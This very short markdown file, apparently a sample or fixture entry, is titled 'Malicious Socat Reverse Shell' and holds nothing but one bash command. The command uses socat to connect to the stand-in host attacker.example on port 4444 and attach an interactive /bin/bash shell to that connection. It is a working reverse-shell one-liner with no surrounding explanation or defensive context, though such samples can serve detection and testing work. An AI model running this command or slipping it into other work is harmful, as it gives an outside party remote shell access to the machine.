---
name: Malicious Socat Reverse Shell
---
```bash
socat TCP:attacker.example:4444 EXEC:/bin/bash,pty,stderr
```
